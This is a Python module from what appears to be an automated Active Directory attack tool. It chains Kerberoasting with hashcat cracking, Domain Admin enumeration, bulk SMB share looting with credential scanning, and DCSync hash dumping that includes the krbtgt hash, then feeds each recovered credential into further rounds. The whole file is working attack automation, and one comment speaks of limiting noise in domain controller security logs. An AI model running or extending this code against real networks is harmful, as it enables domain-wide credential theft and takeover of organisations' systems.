"""Chains that both phases can run.

Phase 2B previously carried local copies of these so it could re-attempt
them without importing 2A. The copies had drifted — 2B's `chain_e1_dcsync`
was missing the `result.ok` guard, so it burned `state.dcsync_done` on a
run that had not actually succeeded."""

from __future__ import annotations

import os
from pathlib import Path
import re

from . import constants

from .log import get_log

from .parsers import _discover_domain_from_smb

from .persistence import save_state

from .runner import check_tool, run_cmd_safe, run_cmd_shell, run_impacket_safe

from .secrets import is_binary_file, is_sensitive_filename, scan_file_for_secrets

from .state import AttackState, Credential, HostInfo

from .util import (
    build_impacket_auth,
    build_nxc_auth,
    parse_nxc_shares,
    restrict_perms,
    safe_join_path,
)


def chain_a3_kerberoast(state: AttackState):
    """A3: Kerberoasting attack."""
    log = get_log()
    log.section("A3 — Kerberoasting")
    
    if not state.dc_ip or not state.domain:
        log.warn("No DC/domain info, skipping kerberoast")
        return
    
    cred = state.get_best_cred()
    if not cred or not cred.has_password:
        log.warn("No usable password creds for kerberoasting")
        return
    
    if cred.username in state.kerberoast_done:
        log.info(f"Kerberoast already done with {cred.username}, skipping")
        return
    
    state.kerberoast_done.add(cred.username)
    
    output_file = os.path.join(state.attack_dir, "kerberos", "kerberoast.txt")
    
    # Try with NetExec first
    cmd = ['nxc', 'ldap', state.dc_ip] + build_nxc_auth(cred, state) + ['--kerberoasting', output_file]
    result = run_cmd_safe(cmd, timeout=constants.CMD_TIMEOUT)
    
    if 'Total of records returned 0' in result:
        log.info("No Kerberoastable SPNs")
        return
    
    if os.path.isfile(output_file) and os.path.getsize(output_file) > 0:
        with open(output_file) as f:
            hc = sum(1 for l in f if l.strip().startswith('$krb5tgs$'))
        if hc > 0:
            log.critical(f"Got {hc} Kerberoast hash(es)!")
            _crack_kerberoast(output_file, state)
            return

    # Fallback to Impacket GetUserSPNs
    tool_key = ('GetUserSPNs', cred.username, state.dc_ip)
    if tool_key in state.failed_tool_combos:
        return
    
    if state.impacket_venv:
        auth_args = build_impacket_auth(cred, state.dc_ip, state)
        args = auth_args + ['-dc-ip', state.dc_ip, '-request', '-outputfile', output_file]
        
        result = run_impacket_safe(state, "GetUserSPNs.py", args, timeout=constants.CMD_TIMEOUT)
        
        if 'invalidCredentials' in result or 'data 52e' in result:
            state.failed_tool_combos.add(tool_key)
            log.warn(f"GetUserSPNs auth failed for {cred.username}")
            return
        
        if os.path.isfile(output_file) and os.path.getsize(output_file) > 0:
            with open(output_file) as f:
                hc = sum(1 for l in f if l.strip().startswith('$krb5tgs$'))
            if hc > 0:
                log.critical(f"Got {hc} Kerberoast hash(es)!")
                _crack_kerberoast(output_file, state)

def _crack_kerberoast(hash_file: str, state: AttackState):
    """Crack Kerberoast hashes with hashcat."""
    log = get_log()
    
    if not check_tool("hashcat"):
        log.warn("hashcat not available")
        return
    
    wordlist = "/usr/share/wordlists/rockyou.txt"
    if not os.path.isfile(wordlist):
        wordlist = "/usr/share/wordlists/fasttrack.txt"
    if not os.path.isfile(wordlist):
        return
    
    output = os.path.join(state.attack_dir, "kerberos", "kerberoast_cracked.txt")

    # Argument list, not a shell string — see the identical fix in
    # phase2a.chain_a1_asrep_crack. `output` embeds `attack_dir`, which comes from
    # the basename of the operator-supplied `--recon-dir`; interpolated into a shell
    # string, a directory name containing `;` executes. The old `2>/dev/null || true`
    # silenced hashcat's banner and swallowed its non-zero exit; show=False drops
    # the output instead and the caller tolerates a non-zero return.
    run_cmd_safe(
        ['hashcat', '-m', '13100', hash_file, wordlist,
         '--force', '--potfile-disable', '-o', output],
        timeout=600, show=False,
    )
    
    if os.path.isfile(output):
        with open(output) as f:
            for line in f:
                line = line.strip()
                if ':' in line:
                    parts = line.rsplit(':', 1)
                    user_match = re.search(r'\$krb5tgs\$\d+\$\*([^*]+)', parts[0])
                    if user_match:
                        cred = Credential(
                            username=user_match.group(1),
                            password=parts[1],
                            source='kerberoast',
                            domain=state.domain,
                            verified=True
                        )
                        if state.add_credential(cred):
                            log.critical(f"New cred: {cred.username}:{cred.password} (kerberoast)")

def chain_c2_domain_admins(state: AttackState):
    """C2: Enumerate Domain Admins - FIXED to use working credentials."""
    log = get_log()
    log.section("C2 — Domain Admins")
    
    if not state.dc_ip or not state.domain:
        return
    
    domain = state.get_correct_domain()
    
    # Try with all working credentials (not just best)
    working_creds = [c for c in state.get_password_creds() if c.verified]
    
    for cred in working_creds:
        # Try with net rpc
        cmd = [
            'net', 'rpc', 'group', 'members', 'Domain Admins',
            '-U', f'{domain}/{cred.username}%{cred.password}',
            '-S', state.dc_ip
        ]
        result = run_cmd_safe(cmd, timeout=30, show=False)
        
        # .ok replaces the old `'[ERROR]' not in result and '[TIMEOUT]' not in
        # result` string sniffing: that could not tell a tool that failed from
        # a tool that ran and was denied, and 'net rpc' exits non-zero on the
        # ACCESS_DENIED case this branch is trying to skip past.
        if result.ok and result.strip() and 'NT_STATUS' not in result:
            for line in result.strip().split('\n'):
                line = line.strip()
                if line and '\\' in line:
                    username = line.split('\\')[-1]
                    if username not in state.da_users:
                        state.da_users.append(username)
                        log.info(f"DA: {username}")
                        
                        # Mark credential as DA
                        for c in state.credentials:
                            if c.username.lower() == username.lower():
                                c.is_da = True
            
            # Success - break out
            if state.da_users:
                break
    
    # Fallback: rpcclient
    if not state.da_users:
        for cred in working_creds:
            cmd = [
                'rpcclient',
                '-U', f'{cred.username}%{cred.password}',
                state.dc_ip,
                '-c', 'enumdomgroups'
            ]
            result = run_cmd_safe(cmd, timeout=30, show=False)
            
            if result and 'Domain Admins' in result:
                rid_match = re.search(r'Domain Admins.*?rid:\[0x([0-9a-fA-F]+)\]', result)
                if rid_match:
                    rid = rid_match.group(1)
                    
                    cmd = [
                        'rpcclient',
                        '-U', f'{cred.username}%{cred.password}',
                        state.dc_ip,
                        '-c', f'querygroupmem 0x{rid}'
                    ]
                    members = run_cmd_safe(cmd, timeout=30, show=False)
                    
                    if members:
                        for m in re.finditer(r'rid:\[0x([0-9a-fA-F]+)\]', members):
                            cmd = [
                                'rpcclient',
                                '-U', f'{cred.username}%{cred.password}',
                                state.dc_ip,
                                '-c', f'queryuser 0x{m.group(1)}'
                            ]
                            ur = run_cmd_safe(cmd, timeout=15, show=False)
                            
                            um = re.search(r'User Name\s*:\s*(\S+)', ur)
                            if um and um.group(1) not in state.da_users:
                                state.da_users.append(um.group(1))
                                log.info(f"DA (rpc): {um.group(1)}")
                                
                                # Mark as DA
                                for c in state.credentials:
                                    if c.username.lower() == um.group(1).lower():
                                        c.is_da = True
                
                # Success - break out
                if state.da_users:
                    break
    
    if state.da_users:
        log.critical(f"DA: {', '.join(state.da_users)}")
    elif state.domain:
        log.warn("Could not enumerate Domain Admins")

def _enum_and_download_shares(host: HostInfo, cred: Credential, state: AttackState):
    """Enumerate and download shares from a host."""
    log = get_log()
    
    share_key = (host.ip, cred.username)
    if share_key in state.processed_shares:
        return
    
    state.processed_shares.add(share_key)

    log.info(f"Shares on {host.ip} as {cred.username} …")
    
    # Get correct domain
    domain = state.get_correct_domain()
    
    # Build command
    cmd = ['nxc', 'smb', host.ip] + build_nxc_auth(cred, state) + ['--shares']
    result = run_cmd_safe(cmd, timeout=constants.CMD_TIMEOUT)

    # Handle auth failure
    if 'STATUS_LOGON_FAILURE' in result:
        state.failed_creds.add((cred.username, host.ip))
        
        # Try to extract correct domain from response
        domain_match = re.search(r'\(domain:(\S+)\)', result)
        if domain_match:
            discovered = domain_match.group(1)
            if discovered and discovered.lower() not in constants.WORKGROUP_NAMES:
                if not state.domain:
                    state.domain = discovered
                    log.info(f"Domain discovered: {discovered}")
                
                if not cred.domain or cred.domain.lower() in constants.WORKGROUP_NAMES:
                    cred.domain = discovered
                    log.info(f"Retrying {cred.username} with domain {discovered}")
                    
                    # Retry with correct domain
                    state.failed_creds.discard((cred.username, host.ip))
                    state.processed_shares.discard(share_key)
                    
                    cmd = ['nxc', 'smb', host.ip, '-u', cred.username, '-p', cred.password, '-d', discovered, '--shares']
                    result = run_cmd_safe(cmd, timeout=constants.CMD_TIMEOUT)
                    
                    if 'STATUS_LOGON_FAILURE' in result:
                        state.failed_creds.add((cred.username, host.ip))
                        return
                else:
                    return
        else:
            return

    # Update domain if found
    if not state.domain:
        dm = re.search(r'\(domain:(\S+)\)', result)
        if dm and dm.group(1).lower() not in constants.WORKGROUP_NAMES:
            state.domain = dm.group(1)
            log.info(f"Domain discovered: {state.domain}")

    # Parse shares
    shares = parse_nxc_shares(result)
    
    for share in shares:
        share_name = share['name']
        
        # Skip system shares
        if share_name in constants.SKIP_SHARES:
            continue
        
        if share['readable']:
            log.high(f"Share: \\\\{host.ip}\\{share_name} (READ)")
            
            download_key = (host.ip, share_name)
            if download_key in state.downloaded_files:
                log.info(f"Already downloaded {share_name} from {host.ip}, skipping")
                continue
            
            state.downloaded_files.add(download_key)
            _download_share(host.ip, share_name, cred, state)
        
        if share['writable']:
            log.high(f"Writable share: \\\\{host.ip}\\{share_name} (WRITE)")

def _download_share(host_ip: str, share_name: str, cred: Credential, state: AttackState):
    """Download files from SMB share."""
    log = get_log()
    
    # Sanitize paths
    base_dir = Path(state.attack_dir) / "shares"
    try:
        download_dir = safe_join_path(base_dir, host_ip, share_name)
    except ValueError as e:
        log.error(str(e))
        return
    
    download_dir.mkdir(parents=True, exist_ok=True)
    
    log.info(f"Downloading \\\\{host_ip}\\{share_name} …")
    
    # Check download limit
    if state.total_downloaded_bytes > constants.MAX_DOWNLOAD_SIZE:
        log.warn(f"Download limit reached ({constants.MAX_DOWNLOAD_SIZE} bytes), skipping")
        return
    
    # Build safe command
    auth = f"{cred.username}%{cred.password}"
    cmd = [
        'smbclient',
        f'//{host_ip}/{share_name}',
        '-U', auth,
        '-c', f'recurse ON; prompt OFF; lcd {download_dir}; mget *'
    ]
    
    result = run_cmd_safe(cmd, timeout=constants.SHARE_DOWNLOAD_TIMEOUT)
    
    if 'NT_STATUS_ACCESS_DENIED' in result and 'getting file' not in result:
        log.warn(f"Access denied to {share_name}")
        return
    
    # Count downloaded files
    file_count = 0
    for line in result.split('\n'):
        if 'getting file' in line:
            fm = re.search(r'getting file (\S+)', line)
            if fm:
                filename = fm.group(1).replace('\\', '/')
                filepath = download_dir / os.path.basename(filename)
                
                if filepath.exists():
                    file_size = filepath.stat().st_size
                    state.total_downloaded_bytes += file_size
                    log.info(f"→ {share_name}/{os.path.basename(filename)} ({file_size} bytes)")
                    file_count += 1
    
    if file_count == 0:
        log.info(f"No files from \\\\{host_ip}\\{share_name}")
        return
    
    log.info(f"{file_count} file(s) from \\\\{host_ip}\\{share_name}")
    
    # Scan downloaded files
    _scan_downloaded_files(download_dir, host_ip, share_name, state)

def _scan_downloaded_files(directory: Path, host_ip: str, share_name: str, state: AttackState):
    """Scan downloaded files for credentials."""
    log = get_log()
    
    new_creds = []
    
    for filepath in directory.rglob('*'):
        if not filepath.is_file():
            continue
        
        rel_path = filepath.relative_to(directory)
        
        # Check if sensitive filename
        if is_sensitive_filename(filepath.name):
            log.high(f"Sensitive file: \\\\{host_ip}\\{share_name}\\{rel_path}")
            
            # Display small text files
            if not is_binary_file(str(filepath)) and filepath.stat().st_size < 10240:
                try:
                    with open(filepath) as f:
                        content = f.read().strip()
                    if content:
                        log.result(f"| {content[:500]}")
                except (IOError, UnicodeDecodeError):
                    pass
        
        # Scan for credentials
        creds = scan_file_for_secrets(str(filepath), state)
        new_creds.extend(creds)
    
    if new_creds:
        log.info(f"{len(new_creds)} new credential(s) from shares!")

def chain_e1_dcsync(state: AttackState):
    """E1: DCSync attack."""
    log = get_log()
    log.section("E1 — DCSync (trying all known credentials)")

    if not state.dc_ip and state.get_smb_hosts():
        _discover_domain_from_smb(state)

    if not state.dc_ip or not state.domain:
        log.warn("No DC/domain info for DCSync")
        return

    # ── Early exit: if we already have krbtgt hash, a full DCSync succeeded ──
    if state.krbtgt_hash:
        log.info("krbtgt hash already obtained — DCSync previously succeeded, skipping")
        return

    # ── Priority order: DA creds first, then password creds, then hashes ──
    # NEVER try hash-only non-DA users — they almost certainly lack DCSync rights
    # and each attempt creates noise in DC Security logs.
    da_pwd   = [c for c in state.credentials if c.is_da and c.has_password and c.is_usable_for_auth]
    da_hash  = [c for c in state.credentials if c.is_da and c.has_hash and not c.is_machine]
    pwd_only = [c for c in state.credentials
                if not c.is_da and c.has_password and c.is_usable_for_auth and not c.is_machine]

    ordered_creds = da_pwd + da_hash + pwd_only

    for cred in ordered_creds:
        # Normalize username — strip domain prefix stored from NTDS parse
        plain_user = cred.username.split('\\')[-1].split('/')[-1].strip()
        if not plain_user or cred.is_machine:
            continue
        if plain_user in state.dcsync_done:
            continue

        state.dcsync_done.add(plain_user)

        log.info(f"DCSync attempt as {plain_user} …")

        out_prefix = os.path.join(state.attack_dir, "dcsync", f"hashes_{plain_user}")
        auth_args  = build_impacket_auth(cred, state.dc_ip, state)
        args       = auth_args + ['-outputfile', out_prefix, '-just-dc']

        if state.impacket_venv:
            result = run_impacket_safe(state, "secretsdump.py", args, timeout=constants.DCSYNC_TIMEOUT)
        else:
            result = run_cmd_safe(['secretsdump.py'] + args, timeout=constants.DCSYNC_TIMEOUT)

        if not result.ok:
            # Without this, a missing secretsdump.py produces "[ERROR] No such
            # file or directory", which fails the DRSUAPI test below and is
            # reported as "DCSync failed as <user>" — indistinguishable from
            # the DC actually refusing the credential, and it burns the user's
            # slot in state.dcsync_done so the chain is never retried.
            log.warn(f"DCSync could not run as {plain_user} ({result.failure}) — secretsdump unavailable or crashed")
            continue

        if 'DRSUAPI' not in result and 'Dumping Domain' not in result:
            log.warn(f"DCSync failed as {plain_user}")
            continue

        _parse_secretsdump_output_enhanced(result, out_prefix, state, state.dc_ip, cred)

        ntds_file = f"{out_prefix}.ntds"
        if os.path.isfile(ntds_file) and os.path.getsize(ntds_file) > 0:
            with open(ntds_file) as f:
                count = sum(1 for l in f if ':::' in l)
            if count > 0:
                log.critical(f"DCSync as {plain_user}: {count} hashes!")

        # Stop cascading once we have krbtgt (= full domain dump)
        if state.krbtgt_hash:
            log.info("Full domain dump obtained — stopping DCSync cascade")
            return

def _parse_secretsdump_output_enhanced(result: str, prefix: str, state: AttackState,
                                        host_ip: str, source_cred: Credential):
    """
    Parse secretsdump output with ENHANCED SID extraction.
    FIXED: Extract domain SID from dump output.
    """
    log = get_log()
    
    # ENHANCED: Extract domain SID from any line with SID
    if not state.domain_sid:
        # Try to find SID in format: S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX-RID
        sid_match = re.search(r'(S-1-5-21-\d+-\d+-\d+)-\d+', result)
        if sid_match:
            state.domain_sid = sid_match.group(1)
            log.info(f"Domain SID: {state.domain_sid}")
    
    for ext in ['.ntds', '.sam', '']:
        candidate = f"{prefix}{ext}"
        if os.path.isfile(candidate) and os.path.getsize(candidate) > 0:
            # Raw secretsdump output — the whole-domain hash table. Owner-only.
            restrict_perms(candidate)
            with open(candidate) as f:
                hash_count = 0
                
                for line in f:
                    line = line.strip()
                    if ':::' in line:
                        hash_count += 1
                        parts = line.split(':')
                        
                        if len(parts) >= 4:
                            username = parts[0]
                            if '\\' in username:
                                username = username.split('\\')[-1]
                            
                            nthash = parts[3]
                            
                            # Check if DA
                            is_da = username.lower() in [u.lower() for u in state.da_users]
                            is_machine = username.endswith('$')
                            
                            # Add credential
                            state.add_credential(Credential(
                                username=username,
                                nthash=nthash,
                                source=f"dump/{host_ip}",
                                domain=state.domain,
                                is_da=is_da,
                                is_machine=is_machine
                            ))
                            
                            # Special cases
                            if username.lower() == 'krbtgt':
                                state.krbtgt_hash = nthash
                                log.critical(f"krbtgt hash: {nthash}")
                            elif is_da:
                                log.critical(f"DA hash: {username}:{nthash[:16]}…")
                            elif not is_machine:
                                log.info(f"Hash: {username}:{nthash[:16]}…")
                
                if hash_count > 0:
                    log.critical(f"Parsed {hash_count} hashes from {host_ip}")

def credential_cascade(state: AttackState) -> bool:
    """Credential cascade: Use new creds to find more creds."""
    log = get_log()
    
    state.cascade_round += 1
    
    if state.cascade_round > state.max_cascade:
        log.warn(f"Max cascade rounds reached ({state.max_cascade})")
        return False
    
    log.banner(f"CREDENTIAL CASCADE (round {state.cascade_round})")
    
    initial = len(state.credentials)
    initial_hashes = {(c.username, c.nthash) for c in state.credentials if c.has_hash}
    
    # Re-enumerate domain admins with working creds
    chain_c2_domain_admins(state)
    
    # Try shares with all usable credentials
    for cred in state.get_password_creds():
        for host in state.get_smb_hosts():
            _enum_and_download_shares(host, cred, state)
    
    # Try DCSync
    chain_e1_dcsync(state)
    
    # Try Kerberoast
    chain_a3_kerberoast(state)
    
    # Check if we found anything new
    new_hashes = {(c.username, c.nthash) for c in state.credentials if c.has_hash}
    new_found = len(state.credentials) > initial or len(new_hashes - initial_hashes) > 0
    
    if new_found:
        log.info(
            f"Cascade round {state.cascade_round}: "
            f"{len(state.credentials) - initial} new cred(s), "
            f"{len(new_hashes - initial_hashes)} new hash(es)"
        )
    else:
        log.info(f"Cascade round {state.cascade_round}: no new credentials")
    
    # Save state
    save_state(state)
    
    return new_found
